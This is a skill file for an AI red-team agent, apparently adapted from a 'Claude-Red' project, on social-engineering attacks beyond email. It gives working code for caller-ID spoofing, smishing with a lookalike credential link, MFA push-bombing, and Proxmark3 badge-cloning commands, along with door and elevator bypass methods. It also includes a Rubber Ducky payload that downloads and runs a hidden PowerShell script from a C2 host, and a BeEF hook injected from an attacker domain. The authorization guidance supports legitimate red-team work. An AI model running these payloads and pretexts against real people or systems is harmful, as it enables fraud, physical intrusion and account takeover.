---
name: offensive-social-engineering
description: 'Attacks the human layer for authorized red-team and physical-intrusion engagements —
  every social-engineering vector beyond email phishing. Covers OSINT-driven pretexting and
  persona construction, the psychological trigger set (authority, urgency, social proof,
  reciprocity), vishing (caller-ID spoofing via Twilio/Asterisk, IVR probing), smishing and
  MFA-fatigue, physical intrusion (tailgating, RFID/HID badge cloning with Proxmark3, lock and
  REX-sensor bypass, elevator FEO-K1), weaponized-USB drops (Rubber Ducky, Bash Bunny, O.MG
  cable), and watering-hole planning with BeEF. OSINT depth and a rehearsed, verifiable pretext
  are the discipline; physical work carries extra legal weight. Use when scoping vishing/smishing,
  a physical assessment, a USB-drop test, or building pretexts from reconnaissance. Activates for
  pretext, persona, vishing, caller-ID spoofing, smishing, tailgating, Proxmark3, badge cloning,
  Rubber Ducky, Bash Bunny, O.MG, and watering hole.

  '
domain: cybersecurity
subdomain: social-engineering
tags:
- pretexting
- vishing
- smishing
- proxmark3
- badge-cloning
- rubber-ducky
- bash-bunny
- watering-hole
- OSINT
- ATT&CK-T1598
- ATT&CK-T1566.004
- ATT&CK-T1091
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1598
- T1566.004
- T1091
- T1189
- T1200
related_skills:
- conducting-social-engineering-pretext-call
- offensive-phishing
- performing-physical-intrusion-assessment
- performing-open-source-intelligence-gathering
---
# Offensive: Social Engineering (Beyond Email)

## When to Use

Use this skill when the engagement tests the human layer through channels email phishing does not
cover: a phone (vishing), a text (smishing), a building (physical intrusion), or a planted device
(USB drop, O.MG cable). You are simulating an adversary who fuses OSINT, psychological pressure,
and physical access to bypass controls at the point where policy meets a real person.

High-value vectors, matched to what an engagement usually wants:

- **Vishing high-trust roles** (helpdesk, finance, new hires) — a live call adapts to objections
  in ways email cannot, and often hands off to an Evilginx link mid-call.
- **Physical intrusion** — tailgating + a cloned badge tests guards, mantraps, and challenge
  culture; the highest legal-risk vector, so scope it tightly.
- **USB drops** — Rubber Ducky/Bash Bunny/O.MG test whether curiosity plus an unlocked USB port
  yields code execution or captured hashes.
- **Smishing / MFA fatigue** — SMS has high open rates and weak filtering; pairs with credential
  stuffing for push-bombing.

**Authorization:** this is the most legally sensitive skill in the library. Written scope must
cover *each* vector; physical work adds trespass, impersonation, and recording-consent law that
varies by jurisdiction. Carry an authorization letter (a "get-out-of-jail" letter) during any
physical assessment, agree safety words and escalation limits, and keep an emergency contact list
(client POC, legal, physical safety). Never impersonate actual law enforcement or government.

## Prerequisites

- OSINT tooling: `theHarvester`, `recon-ng`, `linkedin2username`/`CrossLinked`, and the target's
  public footprint (LinkedIn, job posts, Glassdoor, Street View).
- Vishing: a Twilio account or an Asterisk PBX on a VPS with a SIP trunk that permits caller-ID
  passthrough; a rehearsed script and objection-handling.
- Smishing: a Twilio (or equivalent) number with link tracking.
- Physical: a **Proxmark3** (RFID/NFC), lock-pick/bypass kit, hi-vis/uniform props, a blank
  lanyard, an FEO-K1 elevator key.
- USB: Hak5 Rubber Ducky and/or Bash Bunny, an O.MG cable, and a tested payload + listener.
- Watering hole: a **BeEF** instance and a candidate site the target frequents.

## The Pretext & Authorization Gate (read first — non-negotiable)

**A pretext that collapses under one verification question, or a vector you can't prove you were
authorized for, is not a test — it is a liability.** Ground every engagement in a rehearsed,
verifiable persona and explicit, per-vector scope.

**NOT acceptable:**
- Improvising a persona with no backstory, no fallback, and no answer to "let me call you back on
  the official number" — it fails and it burns the engagement.
- Recording a call in a two-party-consent jurisdiction without consent — that is a crime, not a
  finding.
- Executing a vector (physical entry, USB, vishing) that the written scope did not name.

**Required for every run:**
- A persona with name, role, real/plausible org, backstory, a verification answer, and a graceful
  fallback exit — rehearsed before contact.
- The authorization letter on your person for physical work, produced immediately if challenged.
- Documentation of every interaction with timestamps (and recordings only where legally permitted).

**Discipline:** if a pretext fails, take the graceful exit and log it — do not push into
territory the scope doesn't cover.

## Workflow

### Step 1 — OSINT and target mapping
Build the intelligence the pretext runs on: org chart, roles, email format, vendors, physical
sites, and communication tools.
```bash
theHarvester -d targetcorp.com -b linkedin,bing -l 500
python3 crosslinked.py -f '{first}.{last}@targetcorp.com' "TargetCorp"   # names -> addresses
recon-ng  # marketplace install all; modules for contacts, hosts, and social profiles
```
Map: who reports to whom, new hires (less likely to challenge), vendor relationships (impersonation
targets), internal tools (Slack/Teams from job posts), and physical details (badge type from
social-media photos, visitor procedure by calling the front desk).

### Step 2 — Persona & pretext construction
```text
Persona
  Name / Role / Org : realistic for region + industry (e.g. a real vendor the target uses)
  Backstory         : why you are contacting them today
  Verification       : what you say if they try to verify ("contract ref CON-2024-0847")
  Fallback           : graceful exit ("I'll have your account manager Sarah coordinate instead")
```
Deploy triggers deliberately, not randomly: **authority** (name internal projects), **urgency**
(artificial deadline), **social proof** ("already confirmed with your colleague"), **reciprocity**
(small favor first), **commitment** (agree to a small ask, then escalate), **rapport** (mirror
style, use their name).

### Step 3 — Vishing (voice)
Stand up a spoofable voice channel:
```bash
# Twilio: place a call with a chosen caller ID pointing at a TwiML script
python3 - <<'PY'
from twilio.rest import Client
c = Client("AC...", "auth_token")
c.calls.create(to="+1XXXXXXXXXX", from_="+1XXXXXXXXXX",
               url="https://your-server/twiml/pretext.xml")
PY
```
```text
# Asterisk extensions.conf — outbound with a custom CallerID (provider must allow passthrough)
[outbound-spoof]
exten => _X.,1,Set(CALLERID(num)=2125551234)
exten => _X.,n,Set(CALLERID(name)=TargetCorp IT)
exten => _X.,n,Dial(SIP/trunk/${EXTEN})
```
Deliver the script conversationally. When a target balks at reading a password aloud, pivot: "I'll
send a secure reset link — confirm your email and I'll stay on the line" (drops an Evilginx lure
mid-call). Probe IVRs for `0`/`#`/`*` operator escapes and default PINs (0000/1234/last-four). See
conducting-social-engineering-pretext-call for the full call runbook.

### Step 4 — Smishing (SMS)
```python
from twilio.rest import Client
c = Client("AC...", "auth_token")
c.messages.create(
  to="+1XXXXXXXXXX", from_="+1XXXXXXXXXX",
  body="Hi John, your VPN certificate expires today. Renew: https://vpn-targetcorp.com/renew?u=john")
```
Patterns: security-alert ("unusual login from <city>"), HR/benefits deadline, delivery/package
confirmation, and **MFA fatigue** — push-bomb the account, then text "approve the next prompt so
we can secure it." Track clicks; every landing page is scope-checked.

### Step 5 — Physical: badge cloning & entry
Most access control is 125 kHz prox — trivially cloneable:
```text
proxmark3> lf hid read                 # read an HID ProxCard   -> TAG ID: 2004XXXXXXXX
proxmark3> lf hid clone -r 2004XXXXXXXX # write to a T5577 blank
proxmark3> hf mf autopwn               # MIFARE Classic: recover keys + dump all sectors
proxmark3> hf mf cload -f dump.eml     # clone to a compatible card
```
Capture a badge via a concealed long-range reader near an entry/elevator, a social approach ("can
I see your badge? mine stopped working"), or a telephoto photo of a printed number. Entry:
tailgate with hands full or via the smoking area, dress to match (business casual + lanyard; hi-vis
+ clipboard for maintenance), enter during high-traffic windows. Bypass: pick/bump/shim, under-door
tool on outward-opening doors, trigger a REX motion sensor through a door gap, FEO-K1 for elevators.
See performing-physical-intrusion-assessment for the full physical runbook.

### Step 6 — USB drop / hardware implant
```text
# Rubber Ducky (DuckyScript) — HID keystroke injection, payload only (test the listener first)
DELAY 1000
GUI r
DELAY 500
STRING powershell -w hidden -ep bypass -c "IEX((New-Object Net.WebClient).DownloadString('https://<c2>/s.ps1'))"
ENTER
```
Bash Bunny (`ATTACKMODE ECM_ETHERNET HID`) can run Responder over its USB NIC to grab hashes; the
O.MG cable is a covert keystroke-injection/keylogging implant swapped for a target's charging
cable. Every planted device is inventoried for recovery. USB drops test port lockdown and HID-
attack EDR, not payload sophistication.

### Step 7 — Watering hole (when in scope)
Compromise a site the target frequents rather than the target directly:
```javascript
// Serve a BeEF hook only to the target org's IP ranges (benign content for everyone else)
(function(){
  var ranges = ["203.0.113.","198.51.100."];
  // IP/geo check server-side or via WebRTC; if the visitor matches, inject:
  var s = document.createElement("script");
  s.src = "https://attacker-beef.com/hook.js";
  document.body.appendChild(s);
})();
```
Identify candidate sites via OSINT (industry forums, vendor portals), assess for XSS/CMS/third-
party-widget footholds, and target selectively by IP and browser fingerprint.

## Vector Reference

| Vector | Primary tool | Proof of success |
|--------|-------------|------------------|
| Vishing | Twilio / Asterisk | Recorded call (where legal) yielding creds or a clicked link |
| Smishing | Twilio SMS | Tracked click/submit from an approved target |
| Badge clone | Proxmark3 | Cloned card opens an in-scope reader (witnessed/logged) |
| Tailgating | props + timing | Entry to a restricted area, photo/log evidence |
| USB drop | Rubber Ducky / Bash Bunny / O.MG | Callback/beacon or captured hashes from a target host |
| Watering hole | BeEF | Hooked browser from the target's IP range |

## Validation Gate (before reporting)

Confirm all three — this is the grounding gate that separates a finding from an anecdote:

1. **What did the attacker achieve?** Credentials/session from a call, physical entry to a
   restricted area, a USB callback from a target host, or a hooked browser — with concrete
   evidence (recording/photo/log/beacon), tied to an approved target.
2. **What does the org lose?** Account takeover, unescorted access to sensitive space, code
   execution on an endpoint, or exposure of a process gap (no callback verification, no mantrap,
   open USB ports). State the control that failed.
3. **In scope, legal, and reproducible?** The vector was authorized in writing, recording/entry
   complied with jurisdiction law, and the procedural gap (not a one-off individual lapse) would
   recur. Devices recovered, cloned badges destroyed, infra decommissioned.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Pretext** | The believable scenario and persona that justifies your request for info or access |
| **Vishing** | Voice phishing — a live call, usually with a spoofed caller ID, to extract creds or action |
| **MFA fatigue** | Push-bombing a target then socially nudging them to approve the prompt |
| **Proxmark3** | RFID/NFC research tool used to read and clone HID prox and MIFARE badges |
| **REX sensor** | Request-to-exit motion sensor that can be triggered from outside to open a door |
| **O.MG cable** | A charging cable with a covert wireless implant for keystroke injection and keylogging |

## Tools & Systems

- **theHarvester / recon-ng / CrossLinked** — OSINT to build the org map and email format.
- **Twilio / Asterisk** — spoofable voice and SMS channels for vishing and smishing.
- **Proxmark3** — read/clone RFID and NFC access-control badges.
- **Rubber Ducky / Bash Bunny / O.MG cable** — HID keystroke injection and covert USB implants.
- **BeEF** — browser exploitation framework for watering-hole hooks.
- **Social-Engineer Toolkit (SET)** — payload and cloned-page generation for combined vectors.

## Common Pitfalls

- **Thin pretext.** No backstory or fallback and the persona collapses on the first "let me
  verify" — rehearse depth and an exit before contact.
- **Recording without consent.** Two-party-consent jurisdictions make an unconsented recording a
  crime; know the law before you hit record.
- **Acting outside scope.** Each vector needs its own written authorization; a physical or USB
  test the scope didn't name is unauthorized access.
- **No authorization letter on-site.** If challenged during a physical assessment and you can't
  produce it, you are trespassing — carry it, present it immediately.
- **Losing planted hardware.** Unrecovered USB/O.MG devices and undestroyed cloned badges are a
  real breach you created — inventory and recover everything.
- **Blaming the individual.** The finding is the missing control (no callback verification, no
  mantrap, open ports), not that one employee was fooled.

## Related Skills & Chains

- **conducting-social-engineering-pretext-call** — the detailed call runbook this skill's vishing step drives.
- **offensive-phishing** — email lures that pair with vishing (BazarCall callback) and share the Evilginx AiTM link.
- **performing-physical-intrusion-assessment** — the full physical-entry methodology behind the badge/tailgating step.
- **performing-open-source-intelligence-gathering** — deeper OSINT that feeds persona and target selection.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Methodology synthesized from public
red-team tradecraft (Hadnagy, "Social Engineering: The Science of Human Hacking"; Hak5 and
Proxmark3 documentation) and the MITRE ATT&CK human-vector techniques. Source:
github.com/SnailSploit/Claude-Red*
